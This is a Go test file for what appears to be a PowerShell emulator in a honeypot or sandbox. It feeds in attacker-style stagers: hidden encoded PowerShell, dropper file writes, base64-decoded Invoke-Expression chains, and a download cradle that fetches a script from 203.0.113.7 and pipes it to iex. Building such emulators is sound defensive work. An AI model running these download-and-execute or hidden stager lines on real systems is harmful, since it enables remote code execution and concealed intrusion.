package winshell

import (
	"encoding/base64"
	"fmt"
	"runtime"
	"strings"
	"testing"
)

// psEnc is a powershell -enc command line for script, as stagers send it.
func psEnc(script string) string {
	return "powershell -nop -w hidden -enc " + base64.StdEncoding.EncodeToString(utf16le(script))
}

// The dropper writes in C:\ProgramData with PowerShell and reads the files back, also in a later run.
func TestPSWrite(t *testing.T) {
	h := testHost(t)
	script := strings.Join([]string{
		`'PSRUN' | Out-File C:/ProgramData/wuauclt.ack`,
		`Set-Content -Path "$env:ProgramData\s.txt" -Value 'one','two'`,
		`Add-Content $env:ProgramData\s.txt three`,
		`$p = Join-Path $env:ProgramData 'w.txt'`,
		`[IO.File]::WriteAllText($p, "x=$env:COMPUTERNAME")`,
		`[System.IO.File]::AppendAllText('C:\ProgramData\w.txt', '!')`,
		`Out-File -FilePath (Join-Path -Path $env:ProgramData -ChildPath u8.txt) -InputObject 'abc' -Encoding UTF8`,
		`$b = [Convert]::FromBase64String('TVqQAAMAAAAEAAAA//8AALgAAAAAAAAAQAAAAAAAAAA=')`,
		`[IO.File]::WriteAllBytes("$env:ProgramData\u.bin", $b)`,
		`Get-Content C:\ProgramData\wuauclt.ack`,
		`[IO.File]::ReadAllText($p)`,
		`$t = Get-Content -Path C:\ProgramData\s.txt`,
		`$t`,
		`$env:ProgramData`,
		`'done'`,
		`Join-Path C:/ProgramData/ /Agent`,
		`[IO.Path]::Combine($env:ProgramData, 'Agent', 'cfg.ini')`,
		`[Convert]::FromBase64String('AAEC')`,
		`$z = [Convert]::FromBase64String('AAEC')`,
		`"z=$z"`,
		`whoami > C:\ProgramData\who.txt`,
		`'b' 1>> "$env:ProgramData\who.txt"`,
		`hostname 2>&1`,
	}, "\n")
	o := Run(h, psEnc(script), nil)
	out := strings.ReplaceAll(o.Stdout, "\r\n", "\n")
	if want := "PSRUN\nx=BWP-WEB01!\none\ntwo\nthree\nC:\\ProgramData\ndone\nC:\\ProgramData\\Agent\nC:\\ProgramData\\Agent\\cfg.ini\n0\n1\n2\nz=0 1 2\nBWP-WEB01\n"; out != want || o.Stderr != "" || o.Exit != 0 {
		t.Fatalf("exit %d\nstdout %q\nwant   %q\nstderr %s", o.Exit, out, want, o.Stderr)
	}
	for p, want := range map[string]struct {
		data string
		size int64
	}{
		`C:\ProgramData\wuauclt.ack`: {"PSRUN\r\n", 16},               // Out-File: UTF-16LE with a BOM
		`C:\ProgramData\s.txt`:       {"one\r\ntwo\r\nthree\r\n", 17}, // Set-Content and Add-Content: ANSI
		`C:\ProgramData\w.txt`:       {"x=BWP-WEB01!", 12},            // File.WriteAllText: UTF-8, no BOM
		`C:\ProgramData\u8.txt`:      {"abc\r\n", 8},                  // -Encoding UTF8: with a BOM
	} {
		if c := h.Changes[p]; c.Data != want.data || c.Size != want.size || !strings.EqualFold(c.Meta, `iis apppool\bwpay`) {
			t.Errorf("%s: %q size %d owner %q, want %q size %d", p, c.Data, c.Size, c.Meta, want.data, want.size)
		}
	}
	if c := h.Changes[`C:\ProgramData\who.txt`]; c.Data != "iis apppool\\bwpay\r\nb\r\n" || c.Size != 46 { // > and >> are Out-File
		t.Errorf("who.txt: %q size %d", c.Data, c.Size)
	}
	if c := h.Changes[`C:\ProgramData\u.bin`]; c.Data != "" || c.Size != 32 || c.SHA256 == "" || c.Exe == nil || c.Exe.Kind != "pe" {
		t.Errorf("u.bin: %+v", c)
	}
	h2 := testHost(t)
	h2.Apply(h.Changes)
	if o := Run(h2, `type C:\ProgramData\wuauclt.ack`, nil); o.Stdout != "PSRUN\r\n" {
		t.Errorf("a later run reads back %q %q", o.Stdout, o.Stderr)
	}
}

// A file of more lines that Get-Content reads is a string array: as a string ("$t", a method's
// string argument) its lines join with one space, as PowerShell's $OFS does; displayed, one a line.
func TestPSGetContentText(t *testing.T) {
	h := testHost(t)
	script := strings.Join([]string{
		`Set-Content C:\ProgramData\x.txt 'QUJD','REVG'`,
		`$t = Get-Content C:\ProgramData\x.txt`,
		`[IO.File]::WriteAllBytes('C:\ProgramData\a.bin', [Convert]::FromBase64String($t))`,
		`[IO.File]::WriteAllText('C:\ProgramData\t.txt', $t)`,
		`"t=$t"`,
		`$t`,
	}, "\n")
	o := Run(h, psEnc(script), nil)
	if out := strings.ReplaceAll(o.Stdout, "\r\n", "\n"); out != "t=QUJD REVG\nQUJD\nREVG\n" || o.Stderr != "" {
		t.Errorf("stdout %q stderr %q", out, o.Stderr)
	}
	if c := h.Changes[`C:\ProgramData\a.bin`]; c.Data != "ABCDEF" {
		t.Errorf("a.bin: %q", c.Data)
	}
	if c := h.Changes[`C:\ProgramData\t.txt`]; c.Data != "QUJD REVG" {
		t.Errorf("t.txt: %q", c.Data)
	}
}

// Invoke-Expression runs decoded text statement by statement here; nothing is executed.
func TestPSInvokeExpression(t *testing.T) {
	inner := `'PSRUN' | Out-File C:/ProgramData/wuauclt.ack; whoami`
	b64 := base64.StdEncoding.EncodeToString([]byte(inner))
	b64u := base64.StdEncoding.EncodeToString(utf16le(inner))
	for _, script := range []string{
		`$c = [Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('` + b64 + `')); iex $c`,
		`IEX ([System.Text.Encoding]::Unicode.GetString([System.Convert]::FromBase64String("` + b64u + `")))`,
		`[Text.Encoding]::ASCII.GetString([Convert]::FromBase64String('` + b64 + `')) | Invoke-Expression`,
		`Invoke-Expression -Command "iex ([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('` + b64 + `')))"`,
	} {
		h := testHost(t)
		o := Run(h, psEnc(script), nil)
		if o.Stdout != "iis apppool\\bwpay\r\n" || o.Stderr != "" || h.Changes[`C:\ProgramData\wuauclt.ack`].Data != "PSRUN\r\n" {
			t.Errorf("%s:\n%q %q", script, o.Stdout, o.Stderr)
		}
	}
	// layers past psIexDepth, and text with a statement the emulator does not know, go to the model whole
	deep := `whoami`
	for range psIexDepth + 1 {
		deep = `iex ([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('` + base64.StdEncoding.EncodeToString([]byte(deep)) + `')))`
	}
	for _, script := range []string{deep, `iex 'whoami; Add-Type -TypeDefinition x'`} {
		o := Run(testHost(t), psEnc(script), nil)
		if len(o.Uncovered) != 1 || !strings.Contains(o.Stderr, "malicious content") {
			t.Errorf("%.60s: uncovered %v\n%s", script, o.Uncovered, o.Stderr)
		}
	}
	// a download piped to iex fails at the download
	o := Run(testHost(t), psEnc(`(New-Object Net.WebClient).DownloadString('http://203.0.113.7/a.ps1') | iex`), nil)
	if len(o.Targets) == 0 || !strings.Contains(o.Stderr, "Unable to connect to the remote server") {
		t.Errorf("download | iex: %v %q", o.Targets, o.Stderr)
	}
}

// Writes the identity may not make fail as PowerShell reports them, and the script goes on.
func TestPSWriteErrors(t *testing.T) {
	cases := []struct{ script, want string }{
		{`'x' | Out-File C:\ProgramData\Microsoft\x.txt`, "Out-File : Access to the path 'C:\\ProgramData\\Microsoft\\x.txt' is denied."},
		{`Set-Content C:\ProgramData\No\x.txt 'x'`, "Set-Content : Could not find a part of the path 'C:\\ProgramData\\No\\x.txt'."},
		{`Add-Content -Path C:\Windows\x.txt -Value x`, "PermissionDenied: (C:\\Windows\\x.txt:String) [Add-Content], UnauthorizedAccessException"},
		{`[IO.File]::WriteAllText('C:\Windows\win.ini', 'x')`, `Exception calling "WriteAllText" with "2" argument(s): "Access to the path 'C:\Windows\win.ini' is denied."`},
		{`[IO.File]::ReadAllText('C:\ProgramData\none.txt')`, `Exception calling "ReadAllText" with "1" argument(s): "Could not find file 'C:\ProgramData\none.txt'."`},
		{`[Convert]::FromBase64String('a')`, "FormatException"},
	}
	for _, c := range cases {
		h := testHost(t)
		o := Run(h, psEnc(c.script+"; whoami"), nil)
		if !strings.Contains(o.Stderr, c.want) || o.Stdout != "iis apppool\\bwpay\r\n" || len(o.Uncovered) != 0 {
			t.Errorf("%s:\n%q\n%s", c.script, o.Stdout, o.Stderr)
		}
		for p := range h.Changes {
			if !strings.HasPrefix(strings.ToLower(p), `c:\programdata\`) {
				continue
			}
			t.Errorf("%s: wrote %s", c.script, p)
		}
	}
	if o := Run(testHost(t), psEnc(`'x' | Out-File C:\Windows\x.txt -ErrorAction SilentlyContinue`), nil); o.Stderr != "" || o.Exit != 1 {
		t.Errorf("-ErrorAction SilentlyContinue: exit %d %q", o.Exit, o.Stderr)
	}
}

// > $null and the NUL device discard the output silently; a $null path is a binding error.
func TestPSNull(t *testing.T) {
	for _, script := range []string{
		`whoami > $null`,
		`hostname >> $NULL`,
		`whoami > nul`,
		`'x' >> C:\ProgramData\NUL.txt`,
		`'x' | Out-File nul`,
		`Out-File -FilePath C:/ProgramData/nul -InputObject x`,
	} {
		h := testHost(t)
		o := Run(h, psEnc(script+"; whoami"), nil)
		if o.Stdout != "iis apppool\\bwpay\r\n" || o.Stderr != "" || o.Exit != 0 || len(h.Changes) != 0 {
			t.Errorf("%s: exit %d %q %q, changes %v", script, o.Exit, o.Stdout, o.Stderr, h.Changes)
		}
	}
	for script, want := range map[string]string{
		`'x' | Out-File $null`:                 "Out-File : Cannot bind argument to parameter 'FilePath' because it is null.",
		`Set-Content -Path $null -Value x`:     "Set-Content : Cannot bind argument to parameter 'Path' because it is null.",
		`Add-Content -LiteralPath $null -V x`:  "Add-Content : Cannot bind argument to parameter 'LiteralPath' because it is null.",
		`'x' | Out-File $null -ErrorAction 0`:  "ParameterArgumentValidationErrorNullNotAllowed,Microsoft.PowerShell.Commands.OutFileCommand",
		`Set-Content $null x -ea SilentlyCont`: "InvalidData: (:) [Set-Content], ParameterBindingValidationException",
	} {
		h := testHost(t)
		o := Run(h, psEnc(script+"; whoami"), nil)
		if !strings.Contains(o.Stderr, want) || o.Stdout != "iis apppool\\bwpay\r\n" || len(h.Changes) != 0 {
			t.Errorf("%s: %q %q, changes %v", script, o.Stdout, o.Stderr, h.Changes)
		}
	}
}

// allocMiB is what f allocates, in MiB.
func allocMiB(f func()) uint64 {
	var a, b runtime.MemStats
	runtime.ReadMemStats(&a)
	f()
	runtime.ReadMemStats(&b)
	return (b.TotalAlloc - a.TotalAlloc) >> 20
}

// Values a script builds are capped (psTextMax each, psBuildMax a run, psNestMax deep, psStageMax
// stages): a script past a cap goes to the model whole, and holds little memory on the way.
func TestPSValueCaps(t *testing.T) {
	seed := `$a = '` + strings.Repeat("A", 1024) + `'`
	double := func(step string, n int) string { return seed + strings.Repeat("\n"+step, n) }
	nested := func(n int) string {
		s := "'a'"
		for range n {
			s = "[Convert]::ToBase64String([Text.Encoding]::UTF8.GetBytes(" + s + "))"
		}
		return s
	}
	budget := func(n int) string { // 512 KiB of $a, then n values of 1 MiB
		s := double(`$a = "$a$a"`, 9)
		for i := range n {
			s += fmt.Sprintf("\n$b%d = $a + $a", i)
		}
		return s
	}
	for _, script := range []string{
		double(`$a = "$a$a"`, 12),
		double(`$a = Join-Path $a $a`, 12),
		double(`$a = [IO.Path]::Combine($a, $a)`, 12),
		double(`$a = $a + $a`, 12),
		double(`$a = [Convert]::ToBase64String([Text.Encoding]::Unicode.GetBytes($a))`, 8),
		nested(40),
		budget(8),
		`'x'` + strings.Repeat(` | sc C:\ProgramData\p.txt`, psStageMax),
	} {
		h := testHost(t)
		o := Run(h, psEnc(script+"; whoami"), nil)
		if len(o.Uncovered) != 1 || !strings.Contains(o.Stderr, "malicious content") || len(h.Changes) != 0 {
			t.Errorf("%.80s: uncovered %d, changes %d\n%.200s", script, len(o.Uncovered), len(h.Changes), o.Stderr)
		}
	}
	// under the caps the same scripts run
	want := "a"
	for range 8 {
		want = base64.StdEncoding.EncodeToString([]byte(want))
	}
	h := testHost(t)
	o := Run(h, psEnc(strings.Join([]string{nested(8), budget(6), `$a | Set-Content C:\ProgramData\a.txt`, `'x' | sc C:\ProgramData\p.txt | sc C:\ProgramData\q.txt`}, "\n")), nil)
	if _, q := h.Changes[`C:\ProgramData\q.txt`]; o.Stdout != want+"\r\n" || o.Stderr != "" || h.Changes[`C:\ProgramData\a.txt`].Size != 512<<10+2 || !q {
		t.Errorf("under the caps: %.80q %q, changes %d", o.Stdout, o.Stderr, len(h.Changes))
	}
	// 17 doublings were 128 MiB and about 1 GiB of allocations; printing 512 KiB 100 times stops at psOutMax
	if n := allocMiB(func() { Run(testHost(t), psEnc(double(`$a = "$a$a"`, 17)), nil) }); n > 64 {
		t.Errorf("17 doublings allocated %d MiB", n)
	}
	var printed Out
	if n := allocMiB(func() { printed = Run(testHost(t), psEnc(double(`$a = "$a$a"`, 9)+strings.Repeat("\n$a", 100)), nil) }); n > 64 || len(printed.Uncovered) != 0 || !strings.HasPrefix(printed.Stdout, "AAAA") {
		t.Errorf("100 prints of 512 KiB allocated %d MiB, uncovered %d", n, len(printed.Uncovered))
	}
	// a value given many times in a writer's list builds no more than psTextMax: 512 KiB of bytes
	// (a number a line, or as they are), a Get-Content array of 16 Ki lines, and a list past psListMax
	bytes := double(`$a = "$a$a"`, 9) + "\n$b = [Text.Encoding]::UTF8.GetBytes($a)"
	lines := double(`$a = "$a$a"`, 4) + "\n$b = [Text.Encoding]::UTF8.GetBytes($a)\n$b | Set-Content C:\\ProgramData\\l.txt\n$t = Get-Content C:\\ProgramData\\l.txt"
	// the array is there: 16 Ki lines of "65" (a script that goes to the model is undone, so this is
	// checked on the lines alone)
	if h := testHost(t); len(Run(h, psEnc(lines), nil).Uncovered) != 0 || len(h.Changes[`C:\ProgramData\l.txt`].Data) != 4*(16<<10) {
		t.Errorf("lines: l.txt holds %d bytes", len(h.Changes[`C:\ProgramData\l.txt`].Data))
	}
	for name, script := range map[string]string{
		"bytes":     bytes + "\nSet-Content C:\\ProgramData\\x " + strings.Repeat("$b,", 99) + "$b",
		"byte enc":  bytes + "\nSet-Content C:\\ProgramData\\x -Encoding Byte -Value " + strings.Repeat("$b,", 199) + "$b",
		"lines":     lines + "\nSet-Content C:\\ProgramData\\x " + strings.Repeat("$t,", 999) + "$t",
		"lines out": lines + "\nOut-File C:\\ProgramData\\x -InputObject " + strings.Repeat("$t,", 999) + "$t",
		"long list": "Set-Content C:\\ProgramData\\x -Encoding Byte -Value " + strings.Repeat("1,", psListMax) + "1",
	} {
		h := testHost(t)
		var o Out
		n := allocMiB(func() { o = Run(h, psEnc(script+"; whoami"), nil) })
		if _, wrote := h.Changes[`C:\ProgramData\x`]; n > 64 || wrote || len(o.Uncovered) != 1 || !strings.Contains(o.Stderr, "malicious content") {
			t.Errorf("%s: allocated %d MiB, wrote %v, uncovered %d\n%.200s", name, n, wrote, len(o.Uncovered), o.Stderr)
		}
	}
	// under the caps the same lists write
	h = testHost(t)
	o = Run(h, psEnc(double(`$a = "$a$a"`, 8)+"\n$b = [Text.Encoding]::UTF8.GetBytes($a)\nSet-Content C:\\ProgramData\\x -Encoding Byte -Value $b,$b\n"+
		"Set-Content C:\\ProgramData\\s.txt 'p','q'\n$t = Get-Content C:\\ProgramData\\s.txt\nSet-Content C:\\ProgramData\\y $t,$t"), nil)
	if h.Changes[`C:\ProgramData\x`].Size != 512<<10 || h.Changes[`C:\ProgramData\y`].Data != "p\r\nq\r\np\r\nq\r\n" || len(o.Uncovered) != 0 {
		t.Errorf("lists under the caps: x %d, y %q, uncovered %v", h.Changes[`C:\ProgramData\x`].Size, h.Changes[`C:\ProgramData\y`].Data, o.Uncovered)
	}
}
